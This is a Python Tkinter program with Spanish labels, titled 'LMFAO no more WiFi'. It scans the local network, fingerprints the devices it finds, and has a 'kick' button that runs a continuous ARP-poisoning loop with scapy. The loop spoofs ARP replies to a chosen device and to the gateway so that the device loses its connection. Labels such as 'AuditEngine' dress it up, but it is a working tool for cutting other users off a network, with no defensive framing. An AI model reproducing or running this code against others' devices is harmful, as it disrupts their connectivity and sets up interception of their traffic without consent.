import tkinter as tk
from tkinter import ttk, messagebox
import threading
import socket
import time
import re
import subprocess
from scapy.all import ARP, Ether, srp, sendp, IP, ICMP, sr1, conf

class AuditEngine:
    def __init__(self):
        self.gateway_ip = self.get_default_gateway()
        self.gateway_mac = self.get_mac(self.gateway_ip)
        self.active_kicks = {}
        
        # Prefijos de fabricantes populares
        self.vendors = {
            "00:03:93": "Apple", "00:05:02": "Apple", "00:0A:27": "Apple", "00:0D:93": "Apple",
            "F4:3B:D8": "Intel Corporation", "00:0C:29": "VMware", "08:00:27": "VirtualBox",
            "BC:D1:D3": "Samsung", "50:85:69": "Samsung", "34:2E:B6": "Samsung",
            "B4:F0:5A": "Apple", "14:99:E2": "Apple", "40:83:1D": "Apple",
            "D8:0D:17": "TP-Link", "F4:F2:6D": "TP-Link", "C0:C9:E3": "TP-Link",
            "64:16:7F": "Huawei", "00:E0:FC": "Huawei", "AC:E0:10": "Huawei",
            "74:A7:22": "Apple", "E0:D9:E3": "Apple", "00:1E:E2": "Apple",
            "8C:FD:F0": "Xiaomi", "00:9E:C8": "Xiaomi", "64:09:80": "Xiaomi"
        }

    def get_default_gateway(self):
        try:
            o = subprocess.check_output('route print', shell=True).decode()
            m = re.search(r'0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)', o)
            if m: return m.group(1)
        except: pass
        return "192.168.1.1"

    def get_mac(self, ip):
        try:
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=1, verbose=False, retry=1)
            for _, r in ans: return r.hwsrc
        except: pass
        return None

    def get_vendor(self, mac):
        oui = mac.upper()[:8]
        return self.vendors.get(oui, "Genérico")

    def get_hostname(self, ip):
        try: return socket.gethostbyaddr(ip)[0]
        except: return "N/A"

    def get_os_profile(self, ip, vendor):
        try:
            packet = sr1(IP(dst=ip)/ICMP(), timeout=0.5, verbose=False)
            if packet:
                ttl = packet.getlayer(IP).ttl
                if vendor == "Apple" and ttl == 64: return "iOS (iPhone/iPad)", ttl
                if ttl <= 64: return "Linux/Android", ttl
                if ttl <= 128: return "Windows PC", ttl
        except: pass
        return "N/A", 0

    def get_arp_cache(self):
        devices = {}
        try:
            output = subprocess.check_output('arp -a', shell=True).decode(errors='ignore')
            for ip, mac in re.findall(r'(\d+\.\d+\.\d+\.\d+)\s+([a-f0-9-]{17})', output):
                if ip.startswith("224.") or ip.startswith("239.") or ip.endswith(".255") or ip == self.gateway_ip:
                    continue
                devices[ip] = mac.replace("-", ":").upper()
        except: pass
        return devices

    def start_poisoning(self, target_ip, target_mac):
        if not self.gateway_mac: self.gateway_mac = self.get_mac(self.gateway_ip)
        def attack():
            # UNICAST POISONING
            to_target = Ether(dst=target_mac)/ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=self.gateway_ip)
            to_gateway = Ether(dst=self.gateway_mac)/ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac, psrc=target_ip)
            while self.active_kicks.get(target_ip):
                sendp(to_target, iface=conf.iface, verbose=False)
                sendp(to_gateway, iface=conf.iface, verbose=False)
                time.sleep(2)
        self.active_kicks[target_ip] = True
        threading.Thread(target=attack, daemon=True).start()

class ProfessionalUI:
    def __init__(self, root):
        self.engine = AuditEngine()
        self.root = root
        self.root.title("lmfaogotdeleted - LMFAO no more WiFi")
        self.root.geometry("1100x600")
        self.root.configure(bg="#0F111A")

        # Estilización Dark Mode
        style = ttk.Style()
        style.theme_use("clam")
        style.configure("Treeview", background="#1A1D2B", foreground="#D1D5DB", fieldbackground="#1A1D2B", rowheight=40, font=("Segoe UI", 10))
        style.configure("Treeview.Heading", background="#24283B", foreground="#80A1FF", font=("Segoe UI", 10, "bold"))
        style.map("Treeview", background=[('selected', '#3B4261')])

        # Cabecera
        header = tk.Frame(root, bg="#0F111A", pady=20)
        header.pack(fill=tk.X)
        tk.Label(header, text="lmfaogotdeleted", fg="#80A1FF", bg="#0F111A", font=("Segoe UI Semibold", 22)).pack(side=tk.LEFT, padx=30)
        self.gw_info = tk.Label(header, text=f"GATEWAY: {self.engine.gateway_ip} | {self.engine.gateway_mac}", fg="#565F89", bg="#0F111A", font=("Consolas", 10))
        self.gw_info.pack(side=tk.RIGHT, padx=30)

        # Tabla Principal
        container = tk.Frame(root, bg="#0F111A", padx=30)
        container.pack(fill=tk.BOTH, expand=True)

        cols = ("IP", "FABRICANTE", "HOST", "SISTEMA", "MAC", "ESTADO")
        self.tree = ttk.Treeview(container, columns=cols, show='headings')
        for col in cols:
            self.tree.heading(col, text=col.upper())
            self.tree.column(col, width=160, anchor=tk.CENTER)
        self.tree.pack(fill=tk.BOTH, expand=True)

        # Acciones
        actions = tk.Frame(root, bg="#1A1D2B", pady=20)
        actions.pack(fill=tk.X, side=tk.BOTTOM)
        
        tk.Button(actions, text="ESCANEAR RED", command=self.run_scan, bg="#3B4261", fg="#FFFFFF", font=("Segoe UI Bold", 10), borderwidth=0, padx=25, pady=10).pack(side=tk.LEFT, padx=30)
        tk.Button(actions, text="EXPULSAR", command=self.kick_selected, bg="#F7768E", fg="#FFFFFF", font=("Segoe UI Bold", 10), borderwidth=0, padx=25, pady=10).pack(side=tk.RIGHT, padx=10)
        tk.Button(actions, text="HABILITAR", command=self.restore_selected, bg="#9ECE6A", fg="#1A1D2B", font=("Segoe UI Bold", 10), borderwidth=0, padx=25, pady=10).pack(side=tk.RIGHT, padx=30)

    def run_scan(self):
        for i in self.tree.get_children(): self.tree.delete(i)
        cache = self.engine.get_arp_cache()
        for ip, mac in cache.items():
            vendor = self.engine.get_vendor(mac)
            item = self.tree.insert("", tk.END, values=(ip, vendor, "...", "...", mac, "HABILITADO ✅"))
            threading.Thread(target=self.enrich_row, args=(item, ip, mac, vendor), daemon=True).start()

    def enrich_row(self, item, ip, mac, vendor):
        hostname = self.engine.get_hostname(ip)
        os_label, ttl = self.engine.get_os_profile(ip, vendor)
        status = "EXPULSADO 💀" if self.engine.active_kicks.get(ip) else "HABILITADO ✅"
        self.root.after(0, lambda: self.tree.item(item, values=(ip, vendor, hostname, os_label, mac, status)))

    def kick_selected(self):
        sel = self.tree.selection()
        if not sel: return
        # Extraemos la MAC directamente de la tabla para evitar búsquedas fallidas
        vals = self.tree.item(sel[0])['values']
        ip, mac = str(vals[0]), str(vals[4])
        
        if mac and mac != "...":
            self.engine.start_poisoning(ip, mac)
            self.tree.set(sel[0], "ESTADO", "EXPULSADO")
        else:
            messagebox.showwarning("Error", "No se ha detectado la dirección MAC para este dispositivo.")

    def restore_selected(self):
        sel = self.tree.selection()
        if not sel: return
        ip = self.tree.item(sel[0])['values'][0]
        self.engine.active_kicks[ip] = False
        self.tree.set(sel[0], "ESTADO", "HABILITADO")

if __name__ == "__main__":
    root = tk.Tk()
    app = ProfessionalUI(root)
    root.mainloop()